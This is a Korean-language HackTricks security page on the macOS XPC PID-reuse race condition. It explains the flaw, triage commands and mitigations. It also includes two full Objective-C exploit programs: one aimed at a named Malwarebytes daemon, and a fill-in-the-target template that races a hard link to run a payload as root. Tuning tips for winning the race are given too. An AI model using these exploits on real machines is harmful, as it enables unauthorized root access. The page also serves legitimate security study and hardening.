# <span class="translation-source-anchor" id="macos-pid-reuse"></span>macOS PID 재사용

{{#include ../../../../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pid-reuse"></span>PID 재사용

macOS **XPC 서비스**가 수신한 메시지에 연결된 자격 증명을 사용하는 대신 **PID**를 조회해 호출자를 인증하면 PID 재사용 공격에 취약할 수 있습니다. 실질적인 공격 기법은 PID 네임스페이스가 순환할 때까지 기다리는 것이 아닙니다. 공격자는 XPC 요청을 보내고 즉시 **`posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ)`** 을(를) `POSIX_SPAWN_SETEXEC`과 함께 호출해, 공격자 프로세스의 프로세스 이미지를 **허용된 바이너리로 교체하면서 PID는 그대로 유지**합니다.<sup>[[1]](#references)[[2]](#references)</sup>

서버가 요청을 큐에서 꺼낸 뒤에야 코드 서명, 권한, 경로 또는 부모 프로세스 검사를 위해 해당 숫자 PID를 조회하여 실행 중인 프로세스를 확인한다면, 메시지를 보낸 프로세스가 아니라 교체된 바이너리를 보게 됩니다. `POSIX_SPAWN_START_SUSPENDED`는 서버가 검사하는 동안 신뢰된 대체 프로세스를 종료되지 않고 안정된 상태로 유지합니다.<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="what-is-actually-raced"></span>실제로 경쟁이 벌어지는 대상

취약한 순서는 단순히 “PID가 반복될 수 있다”는 문제가 아니라 **메시지 식별 정보의 TOCTOU**입니다:<sup>[[1]](#references)[[2]](#references)</sup>

1. 공격자 프로세스가 XPC 연결을 설정하거나 다시 활성화하고 권한이 필요한 요청을 큐에 넣습니다.
2. 서비스가 연결의 PID를 `SecCodeRef` 또는 다른 프로세스 객체로 변환하기 전에, 공격자는 `POSIX_SPAWN_SETEXEC`을 사용해 동일한 프로세스를 승인된 실행 파일로 덮어씁니다.
3. 서비스는 해당 PID에 현재 연결된 승인된 이미지를 검증한 다음, 이미 큐에 들어 있는 공격자 제어 요청을 처리합니다.

권한 부여 데이터 흐름에서 PID로 연결되는 부분은 모두 의심해야 합니다. `-[NSXPCConnection processIdentifier]`, `xpc_connection_get_pid` 또는 `audit_token_to_pid`를 호출한 뒤 `SecCodeCopyGuestWithAttributes`/`kSecGuestAttributePid`를 사용하는 경우, `proc_pidpath`, `NSRunningApplication(processIdentifier:)` 또는 사용자 지정 서명 검증기를 사용하는 경우가 이에 해당합니다. 로깅에만 사용되는 PID만으로는 충분하지 않습니다. 해당 PID가 허용/거부 결정에 실제로 사용되는지 확인하세요. 오류 처리 경로도 살펴보세요. 먼저 감사 토큰 조회를 시도하고 실패하면 **PID로 대체**하는 방식은 같은 경쟁 상태를 다시 만듭니다. 이 대체 패턴은 Intego의 권한 있는 XPC 서비스를 분석한 2026년 보고서에서 확인되었습니다.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="fast-static-and-dynamic-triage"></span>신속한 정적 및 동적 분류

연결 처리기에서 시작해 PID를 생성하는 각 호출이 코드 서명, 권한, 실행 파일 경로 또는 버전 검사로 이어지는지 추적하세요. 다음 명령으로 분석 대상 헬퍼를 빠르게 1차 점검할 수 있습니다. 스트립된 바이너리에서도 가져온 심볼, Objective-C 셀렉터 또는 진단 문자열이 흔히 남아 있습니다:<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

```bash
BIN="/path/to/privileged/helper"
nm -um "$BIN" 2>/dev/null | rg 'xpc_connection_get_pid|SecCodeCopyGuestWithAttributes'
otool -ov "$BIN" 2>/dev/null | rg 'processIdentifier|auditToken|setCodeSigningRequirement'
strings -a "$BIN" | rg -i 'guest.*pid|signature.*pid|process identifier|audit token|peer.*requirement'
```

통제된 테스트 중에 PID 출처와 검증기 모두에 중단점을 설정하거나 후킹하세요. `xpc_connection_get_pid` 또는 `-processIdentifier`에서 발견된 항목은 단서일 뿐입니다. 유용한 증거는 요청을 받은 뒤 나중에 **동일한 정수**를 조회하는 것입니다. Frida를 사용하면 애플리케이션별 검증기와 권한이 필요한 셀렉터도 후킹하여 PID 경쟁에서 이겼을 때 해당 셀렉터가 실행되는지 확인할 수 있습니다.<sup>[[3]](#references)</sup>

### <span class="translation-source-anchor" id="exploit-example"></span>익스플로잇 예시

함수 **`shouldAcceptNewConnection`** 또는 이 함수가 호출하는 함수에서 **호출하는** **`processIdentifier`** 를 확인하고 **`auditToken`** 은 호출하지 않는 경우입니다. 이는 감사 토큰이 아니라 **프로세스 PID를 확인**하고 있다는 뜻일 가능성이 매우 높습니다.\
예를 들어 이 이미지에서처럼요(참고 자료에서 가져옴):<sup>[[1]](#references)</sup>

<figure><img src="../../../../../../images/image (306).png" alt="https://wojciechregula.blog/images/2020/04/pid.png"><figcaption></figcaption></figure>

익스플로잇의 두 부분을 확인할 수 있도록 이 예제 익스플로잇을 살펴보세요(다시 말해, 참고 자료에서 가져옴):<sup>[[1]](#references)</sup>

- 여러 포크를 **생성하는** 부분
- **각 포크**는 메시지를 보낸 직후 **`posix_spawn`** 을 실행하는 동안 XPC 서비스로 **페이로드**를 **전송합니다** .

> [!CAUTION]
> Objective-C 프로세스에서 `fork()`와 경쟁할 때는 익스플로잇을 실행하기 전에 `OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES`를 환경 변수로 설정하거나 `__objc_fork_ok` 마커를 포함하세요:
>
> ```objectivec
> asm(".section __DATA,__objc_fork_ok\n"
> "empty:\n"
> ".no_dead_strip empty\n");
> ```

{{#tabs}}
{{#tab name="NSTasks"}}
RC를 악용하기 위해 자식을 실행하는 인수와 **`NSTasks`** 를 사용하는 첫 번째 방법

```objectivec
// Code from https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/
// gcc -framework Foundation expl.m -o expl

#import <Foundation/Foundation.h>
#include <spawn.h>
#include <sys/stat.h>

#define RACE_COUNT 32
#define MACH_SERVICE @"com.malwarebytes.mbam.rtprotection.daemon"
#define BINARY "/Library/Application Support/Malwarebytes/MBAM/Engine.bundle/Contents/PlugIns/RTProtectionDaemon.app/Contents/MacOS/RTProtectionDaemon"

// allow fork() between exec()
asm(".section __DATA,__objc_fork_ok\n"
"empty:\n"
".no_dead_strip empty\n");

extern char **environ;

// defining necessary protocols
@protocol ProtectionService
- (void)startDatabaseUpdate;
- (void)restoreApplicationLauncherWithCompletion:(void (^)(BOOL))arg1;
- (void)uninstallProduct;
- (void)installProductUpdate;
- (void)startProductUpdateWith:(NSUUID *)arg1 forceInstall:(BOOL)arg2;
- (void)buildPurchaseSiteURLWithCompletion:(void (^)(long long, NSString *))arg1;
- (void)triggerLicenseRelatedChecks;
- (void)buildRenewalLinkWith:(NSUUID *)arg1 completion:(void (^)(long long, NSString *))arg2;
- (void)cancelTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)startTrialWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)unredeemLicenseKeyWith:(NSUUID *)arg1 completion:(void (^)(long long))arg2;
- (void)applyLicenseWith:(NSUUID *)arg1 key:(NSString *)arg2 completion:(void (^)(long long))arg3;
- (void)controlProtectionWithRawFeatures:(long long)arg1 rawOperation:(long long)arg2;
- (void)restartOS;
- (void)resumeScanJob;
- (void)pauseScanJob;
- (void)stopScanJob;
- (void)startScanJob;
- (void)disposeOperationBy:(NSUUID *)arg1;
- (void)subscribeTo:(long long)arg1;
- (void)pingWithTag:(NSUUID *)arg1 completion:(void (^)(NSUUID *, long long))arg2;
@end

void child() {

    // send the XPC messages
    NSXPCInterface *remoteInterface = [NSXPCInterface interfaceWithProtocol:@protocol(ProtectionService)];
    NSXPCConnection *xpcConnection = [[NSXPCConnection alloc] initWithMachServiceName:MACH_SERVICE options:NSXPCConnectionPrivileged];
    xpcConnection.remoteObjectInterface = remoteInterface;

    [xpcConnection resume];
    [xpcConnection.remoteObjectProxy restartOS];

    char target_binary[] = BINARY;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

bool create_nstasks() {

    NSString *exec = [[NSBundle mainBundle] executablePath];
    NSTask *processes[RACE_COUNT];

    for (int i = 0; i < RACE_COUNT; i++) {
        processes[i] = [NSTask launchedTaskWithLaunchPath:exec arguments:@[ @"imanstask" ]];
    }

    int i = 0;
    struct timespec ts = {
        .tv_sec = 0,
        .tv_nsec = 500 * 1000000,
    };

    nanosleep(&ts, NULL);
    if (++i > 4) {
        for (int i = 0; i < RACE_COUNT; i++) {
            [processes[i] terminate];
        }
        return false;
    }

    return true;
}

int main(int argc, const char * argv[]) {

    if(argc > 1) {
        // called from the NSTasks
        child();

    } else {
        NSLog(@"Starting the race");
        create_nstasks();
    }

    return 0;
}
```

{{#endtab}}

{{#tab name="fork"}}
이 예제에서는 원시 **`fork`** 를 사용해 **PID 경쟁 조건을 악용할 자식 프로세스**를 실행한 다음, 하드 링크를 통한 **또 다른 경쟁 조건을 악용합니다:**

```objectivec
// export OBJC_DISABLE_INITIALIZE_FORK_SAFETY=YES
// gcc -framework Foundation expl.m -o expl

#include <Foundation/Foundation.h>
#include <spawn.h>
#include <pthread.h>

// TODO: CHANGE PROTOCOL AND FUNCTIONS
@protocol HelperProtocol
- (void)DoSomething:(void (^)(_Bool))arg1;
@end

// Global flag to track exploitation status
bool pwned = false;

/**
 * Continuously overwrite the contents of the 'hard_link' file in a race condition to make the
 * XPC service verify the legit binary and then execute as root out payload.
 */
void *check_race(void *arg) {
    while(!pwned) {
        // Overwrite with contents of the legit binary
        system("cat ./legit_bin > hard_link");
        usleep(50000);

        // Overwrite with contents of the payload to execute
        // TODO: COMPILE YOUR OWN PAYLOAD BIN
        system("cat ./payload > hard_link");
        usleep(50000);
    }
    return NULL;
}

void child_xpc_pid_rc_abuse(){
    // TODO: INDICATE A VALID BIN TO BYPASS SIGN VERIFICATION
    #define kValid "./Legit Updater.app/Contents/MacOS/Legit"
    extern char **environ;

    // Connect with XPC service
    // TODO: CHANGE THE ID OF THE XPC TO EXPLOIT
    NSString*  service_name = @"com.example.Helper";
    NSXPCConnection* connection = [[NSXPCConnection alloc] initWithMachServiceName:service_name options:0x1000];
    // TODO: CNAGE THE PROTOCOL NAME
    NSXPCInterface* interface = [NSXPCInterface interfaceWithProtocol:@protocol(HelperProtocol)];
    [connection setRemoteObjectInterface:interface];
    [connection resume];

    id obj = [connection remoteObjectProxyWithErrorHandler:^(NSError* error) {
        NSLog(@"[-] Something went wrong");
        NSLog(@"[-] Error: %@", error);
    }];

    NSLog(@"obj: %@", obj);
    NSLog(@"conn: %@", connection);

    // Call vulenrable XPC function
    // TODO: CHANGE NAME OF FUNCTION TO CALL
    [obj DoSomething:^(_Bool b){
        NSLog(@"Response, %hdd", b);
    }];

    // Change current process to the legit binary suspended
    char target_binary[] = kValid;
    char *target_argv[] = {target_binary, NULL};
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    short flags;
    posix_spawnattr_getflags(&attr, &flags);
    flags |= (POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED);
    posix_spawnattr_setflags(&attr, flags);
    posix_spawn(NULL, target_binary, NULL, &attr, target_argv, environ);
}

/**
 * Function to perform the PID race condition using children calling the XPC exploit.
 */
void xpc_pid_rc_abuse() {
    #define RACE_COUNT 1
    extern char **environ;
    int pids[RACE_COUNT];

    // Fork child processes to exploit
    for (int i = 0; i < RACE_COUNT; i++) {
        int pid = fork();
        if (pid == 0) {  // If a child process
            child_xpc_pid_rc_abuse();
        }
        printf("forked %d\n", pid);
        pids[i] = pid;
    }

    // Wait for children to finish their tasks
    sleep(3);

    // Terminate child processes
    for (int i = 0; i < RACE_COUNT; i++) {
        if (pids[i]) {
            kill(pids[i], 9);
        }
    }
}

int main(int argc, const char * argv[]) {
    // Create and set execution rights to 'hard_link' file
    system("touch hard_link");
    system("chmod +x hard_link");

    // Create thread to exploit sign verification RC
    pthread_t thread;
    pthread_create(&thread, NULL, check_race, NULL);

    while(!pwned) {
        // Try creating 'download' directory, ignore errors
        system("mkdir download 2>/dev/null");

        // Create a hardlink
        // TODO: CHANGE NAME OF FILE FOR SIGN VERIF RC
        system("ln hard_link download/legit_bin");

        xpc_pid_rc_abuse();
        usleep(10000);

        // The payload will generate this file if exploitation is successful
        if (access("/tmp/pwned", F_OK ) == 0) {
            pwned = true;
        }
    }

    return 0;
}
```

{{#endtab}}
{{#endtabs}}

## <span class="translation-source-anchor" id="making-the-race-reproducible"></span>경쟁 조건을 재현 가능하게 만들기

다음 튜닝 지점은 작동하는 PID 재사용 익스플로잇과 최근의 권한 헬퍼 테스트에서 반복적으로 나타납니다:<sup>[[1]](#references)[[3]](#references)</sup>

- 요청을 보내고 즉시 `posix_spawn`을 호출하세요. 응답을 기다리면 **안 됩니다** . 이미지 교체 후 서버가 PID를 조회할 때 요청은 이미 대기열에 있어야 합니다.
- `POSIX_SPAWN_SETEXEC | POSIX_SPAWN_START_SUSPENDED`를 함께 사용하세요. 첫 번째 플래그는 경쟁 중인 프로세스의 PID를 유지하고, 두 번째 플래그는 검증 전에 유효한 대상이 종료되거나 상태가 바뀌지 않도록 합니다.
- 수명이 짧은 경쟁 프로세스를 여러 개 사용하고 연결/요청/exec 전체 시퀀스를 재시도하세요. 최적 개수는 대상에 따라 다릅니다. 자식 프로세스를 지나치게 많이 만들면 서비스가 느려져 오히려 경쟁 구간이 불리해질 수 있습니다.
- 대체 프로세스는 서버의 **전체** 요구 사항을 충족해야 합니다. 가능하면 정식 클라이언트 바이너리를 재사용하고, 먼저 `codesign -d -r- "/path/to/client.app"`로 지정 요구 사항을 확인하세요.
- 먼저 무해한 내보내기 선택자나 읽기 전용 메서드를 호출하세요. 이렇게 하면 인증에 성공했는지와 이후의 권한 있는 원시 기능을 성공적으로 악용했는지를 구분할 수 있습니다.

## <span class="translation-source-anchor" id="avoiding-the-pid-bridge"></span>PID 브리지 피하기

macOS 13 이상에서는 Foundation이 `-[NSXPCConnection setCodeSigningRequirement:]`을 제공합니다. 피어 요구 사항은 한 번만, 그리고 `resume`하기 **전에** 설정하세요. 형식이 잘못된 요구 사항 문자열은 예외(또는 Swift 치명적 오류)를 발생시키며, 요구 사항을 충족하지 않는 피어의 메시지가 오면 연결이 무효화됩니다. 이를 통해 애플리케이션 코드에서 PID를 조회하지 않고도 XPC가 피어의 코드 ID를 확인할 수 있습니다.<sup>[[6]](#references)</sup>

```objectivec
- (BOOL)listener:(NSXPCListener *)l shouldAcceptNewConnection:(NSXPCConnection *)c {
    @try {
        NSString *req = @"anchor apple generic and identifier \"com.example.client\" "
                         @"and certificate leaf[subject.OU] = \"TEAMID\"";
        [c setCodeSigningRequirement:req];
    } @catch (NSException *e) {
        return NO;
    }
    c.exportedInterface = [NSXPCInterface interfaceWithProtocol:@protocol(Helper)];
    c.exportedObject = self;
    [c resume];
    return YES;
}
```

macOS 26 이상에서 사용하는 최신 저수준 리스너 API의 경우, `xpc_listener_set_peer_requirement`은 리스너가 비활성 상태일 때 검증된 `xpc_peer_requirement_t`을 적용합니다. XPC는 요구 사항을 충족하지 않는 요청을 버립니다. 리스너에서 생성된 피어 세션은 이 요구 사항을 **상속하지 않으므로** , 해당 세션이 권한 있는 작업을 승인하는 경우 적절한 세션 요구 사항도 적용하세요.<sup>[[7]](#references)</sup>

> [!WARNING]
> 실제 `SecCode` 조회에 사용하려고 감사 토큰을 복사한 다음 다시 PID로 변환하는 방식으로 이 문제를 “해결”하지 마세요. 권한 부여 결정을 내릴 때까지 감사 토큰에서 파생된 ID를 유지하거나, 처음부터 끝까지 XPC 피어 요구 사항 API를 사용하세요.<sup>[[2]](#references)[[6]](#references)</sup> 연결 전체에 적용되는 감사 토큰 API에도 별도의 경쟁 조건 유형이 있습니다. [macOS xpc_connection_get_audit_token 공격](macos-xpc_connection_get_audit_token-attack.md)에서 다룹니다.

## <span class="translation-source-anchor" id="other-examples"></span>다른 예제

- [**Intego X9: macOS 바이러스 백신이 PID를 신뢰하면 안 되는 이유**](https://blog.quarkslab.com/intego_lpe_macos_2.html) - PID로 클라이언트를 인증하는 백신의 권한이 높은 도우미를 대상으로 한 LPE입니다.<sup>[[3]](#references)</sup>
- [**macOS에서 권한 상승을 위해 GOG Galaxy XPC 서비스 악용하기**](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)<sup>[[4]](#references)</sup>
- [**Rootpipe의 부활 (2부)**](https://objective-see.org/blog/blog_0x41.html)<sup>[[5]](#references)</sup>



## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [XPC 악용 배우기 - 2부: PID는 거부하세요!](https://wojciechregula.blog/post/learn-xpc-exploitation-part-2-say-no-to-the-pid/)
- [2] [PID를 신뢰하지 마세요! 간단한 로직 버그와 그 버그를 찾는 방법에 관한 이야기 - Samuel Groß (WarCon 2018)](https://saelo.github.io/presentations/warcon18_dont_trust_the_pid.pdf)
- [3] [Intego X9: macOS 바이러스 백신이 PID를 신뢰하면 안 되는 이유](https://blog.quarkslab.com/intego_lpe_macos_2.html)
- [4] [macOS에서 권한 상승을 위해 GOG Galaxy XPC 서비스 악용하기](https://www.ibm.com/think/x-force/exploiting-gog-galaxy-xpc-service-privilege-escalation-macos)
- [5] [Rootpipe의 부활 (2부)](https://objective-see.org/blog/blog_0x41.html)
- [6] [Apple 개발자 — `NSXPCConnection.setCodeSigningRequirement`](https://developer.apple.com/documentation/foundation/nsxpcconnection/setcodesigningrequirement(_:))
- [7] [Apple 개발자 — `xpc_listener_set_peer_requirement`](https://developer.apple.com/documentation/xpc/xpc_listener_set_peer_requirement)

{{#include ../../../../../../banners/hacktricks-training.md}}
